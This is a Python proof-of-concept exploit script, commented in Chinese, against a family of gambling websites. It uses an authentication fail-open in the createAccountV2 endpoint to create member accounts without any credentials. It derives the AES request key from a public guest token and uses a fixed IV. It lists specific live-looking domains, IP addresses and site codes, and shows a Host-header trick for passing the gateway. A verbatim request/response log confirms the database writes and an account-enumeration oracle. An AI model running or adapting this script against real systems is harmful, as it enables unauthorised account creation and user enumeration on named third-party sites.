#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
同族博彩站群 /hall/api/agent/promote/createAccountV2 零凭据真实开户 PoC

原理：agent-server 写接口认证层 fail-open —— 完全不带 token 头仍进入业务 handler，
      因此无任何账号即可 createAccountV2 真实创建会员账号。
核心判据：同一用户名 1~2s 内重放，响应从 code:1 翻成 code:1038
          「会员账号已存在，不能开户」= 首次请求真实写库（不是空转）。

用法：
  # 实例 D：api_domain 域直连（siteCode 1233）
  python3 createAccountV2_zerocred.py --base https://2qrk8vw7cxb.cc --site 1233

  # 实例 C：裸 IP + Host 头穿透 41009110 网关路由门
  python3 createAccountV2_zerocred.py --base https://157.185.143.96 \
      --host a13g05s9.gbhhdjsym071508.cc --site 1386

  # 实例 A/B：域名/节点直连
  python3 createAccountV2_zerocred.py --base https://houd87jiasu43.adkjlove.com --site 1565
  python3 createAccountV2_zerocred.py --base https://143.20.213.178 --site 1382

依赖：pip install pycryptodome requests
注意：requests 必须 trust_env=False（不走平台流量代理）；请求串行，间隔 >= 1.6s。
"""
import argparse
import base64
import hashlib
import json
import random
import string
import sys
import time

import requests
from Crypto.Cipher import AES

IV = b"5421698523412578"          # 该族固定 IV
TIMEOUT = 20


# ---------- chipher 通道 ----------
def pad_zero(data: bytes) -> bytes:
    r = len(data) % 16
    return data if r == 0 else data + b"\x00" * (16 - r)


def k1(token: str) -> bytes:
    """key = md5(token + md5(token).hexdigest()).hexdigest()[2:18]"""
    inner = hashlib.md5(token.encode()).hexdigest()
    return hashlib.md5((token + inner).encode()).hexdigest()[2:18].encode()


def enc(obj: dict, token: str) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(k1(token), AES.MODE_CBC, IV).encrypt(pad_zero(raw))).decode()


def dec(text: str, token: str):
    """响应可能是密文也可能直接是明文 JSON / 'Not Found'，都要兜住。"""
    text = text.strip()
    try:
        raw = AES.new(k1(token), AES.MODE_CBC, IV).decrypt(base64.b64decode(text)).rstrip(b"\x00")
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        try:
            return json.loads(text)
        except Exception:
            return {"_raw": text[:400]}


# ---------- 主流程 ----------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://<api_domain 或 同后端 IP>")
    ap.add_argument("--host", default=None, help="裸 IP 入口时必填：真实 vhost 域名（Host 头）")
    ap.add_argument("--site", required=True, help="siteCode，如 1233 / 1386 / 1565 / 1382")
    ap.add_argument("--username", default=None, help="默认随机 10 位")
    ap.add_argument("--password", default=None, help="默认随机，仅本次使用")
    ap.add_argument("--delay", type=float, default=1.6, help="首打与重放间隔秒，默认 1.6")
    a = ap.parse_args()

    rnd = lambda n: "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))
    username = a.username or "qa" + rnd(8)
    password = a.password or (rnd(6) + "!A1a")

    s = requests.Session()
    s.trust_env = False                      # 关键：不走平台代理
    domain = a.host or a.base.split("://")[-1].split("/")[0]
    headers = {
        "siteCode": a.site,
        "currency": "CNY",
        "language": "zh-CN",
        "platformType": "5",
        "Web-Version": "v7.6.7",
        "domain": domain,
        "Origin": a.base,
        "Referer": a.base + "/",
        "x-device": "0-1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    }
    if a.host:
        headers["Host"] = a.host   # 裸 IP 必须补，否则 err_code=41009110

    # 0) 匿名取公开静态 guest token（只是派生密钥的种子，不是身份）
    r = s.post(f"{a.base}/hall/api/gohal/getSysInfo",
               headers={**headers, "Content-Type": "application/json;charset=UTF-8",
                        "x-data-mode": "plain"},
               data="{}", timeout=TIMEOUT, verify=False)
    j = r.json()
    token = j.get("data", {}).get("token") or j.get("token")
    if not token:
        print("[!] 取 token 失败，原始响应：", r.text[:400])
        sys.exit(2)
    print(f"[0] guest token = {token}   (site={a.site})")

    biz = {**headers, "Content-Type": "text/plain", "x-data-mode": "chipher"}
    # 注意：token 头必须【整字段删除】，填随机假值会撞网关 41009/410099

    # 1) 首次创建
    body = {"username": username, "password": password, "userType": 1}
    r1 = s.post(f"{a.base}/hall/api/agent/promote/createAccountV2",
                headers=biz, data=enc(body, token), timeout=TIMEOUT, verify=False)
    d1 = dec(r1.text, token)
    print(f"[1] create({username})  HTTP {r1.status_code}  ->  {d1}")
    for h in ("x-env-go-biz-agent-server", "x-env-go-biz-member-center-v2"):
        if h in r1.headers:
            print(f"    {h}: {r1.headers[h]}")

    # 2) 落库自证：同名重放（核心判据）
    time.sleep(a.delay)
    r2 = s.post(f"{a.base}/hall/api/agent/promote/createAccountV2",
                headers=biz, data=enc(body, token), timeout=TIMEOUT, verify=False)
    d2 = dec(r2.text, token)
    print(f"[2] replay({username})  HTTP {r2.status_code} / {len(r2.content)}B  ->  {d2}")

    code2 = str(d2.get("code", ""))
    if code2 == "1038" or d2.get("errorCode") == 41061038:
        print("[+] 命中：1038「会员账号已存在」=> 首次请求真实写库，零凭据开户成立，"
              "且 code:1/1038 二分构成账号存在性枚举面。")
    elif code2 == "1":
        print("[-] 重放仍 code:1：可能①未真实落库 ②同名被 normalize 跳过。"
              "先换随机新名重测，仍 code:1 则本条判据不成立（证伪）。")
    else:
        print("[?] 非预期档位，检查头族/key 派生/是否被网关拦（41009110 / 410099 / 2006）。")

    # 3) 权限门（可选对照）：16=专业代理应被 41060 拦
    time.sleep(a.delay)
    r3 = s.post(f"{a.base}/hall/api/agent/promote/createAccountV2", headers=biz,
                data=enc({"username": "qa" + rnd(8), "password": password, "accountType": 16},
                         token), timeout=TIMEOUT, verify=False)
    print(f"[3] accountType=16  ->  {dec(r3.text, token)}")

    print(f"\n[i] 测试账号：{username} / <REDACTED>（如需清理请按业务侧流程处理）")


if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings()
    main()

# ---------------------------------------------------------------------------
# 实例 D（siteCode=1233，2026-11-10 实测，finding_id=1410）逐字记录
# ---------------------------------------------------------------------------
# 阳性基线（取种子 token，非身份）：
#   POST /hall/api/gohal/getSysInfo?siteCode=1233&currency=CNY&language=zh&platformType=web
#   Host: 2qrk8vw7cxb.cc ; Content-Type: application/json ; x-data-mode: plain
#   siteCode: 1233 ; currency: CNY ; language: zh ; platformType: web
#   => HTTP/2 200 / 8387B
#      x-env-go-biz-gohal-server: 0
#      Set-Cookie: UserKey=HPA1-...
#      {"code":1,"msg":"返回成功","data":{"token":"<站点公开 staticToken>","registermode":3,...}}
#   k1 = md5(token + md5(token).hexdigest()).hexdigest()[2:18]  (本例 = 46233ef7d5e864a0)
#
# 阴性基线：
#   POST /hall/api/agent/promote/qaRndaxor950b?siteCode=1233&...   => 404 / 9B "Not Found"，无 x-env 头
#
# 首打（无 Cookie / 无 Authorization / token 头整字段删除）：
#   POST /hall/api/agent/promote/createAccountV2?siteCode=1233&currency=CNY&language=zh&platformType=web
#   Content-Type: text/plain ; x-data-mode: chipher ; siteCode:1233 ; currency:CNY ; language:zh
#   platformType:web ; domain:82.109.168.77:57597 ; x-version:1.0.0.1 ; devicetype:1
#   body = base64(AES-128-CBC-ZeroPadding(k1, IV="5421698523412578")(
#            {"username":"qa1233hsedlr","password":"<REDACTED>","userType":1}))
#   => HTTP/2 200 / 128B
#      x-env-go-biz-agent-server: 0
#      x-env-go-biz-member-center-v2: 0
#      x-env-go-biz-risk-server: 0
#      x-env-go-biz-active-server-v2: 0
#      {"code":1,"msg":"返回成功","time":...,"data":{"username":"","password":""}}
#
# 1.8s 后同密文体重放：
#   => HTTP/2 200 / 98B
#      {"errorCode":41061038,"code":1038,"msg":"会员账号已存在，不能开户","time":...}
#   ⇒ 首次请求真实写库；code:1 / 1038 二值分叉即零凭据账号存在性枚举 oracle。
#
# 边界（不夸大）：/hall/api/member/login 三种形态（plain 最小体 / plain 全 13 字段 + version:9 / chipher）
#   恒 403 / 13B "403 forbidden" + Set-Cookie: acw_tc=...，无 x-env 头 ⇒ 边缘 WAF，非整站不可达
#   （同轮 getSysInfo 200/8387B）。能否换到正式会话未判定，本条不主张已取得身份。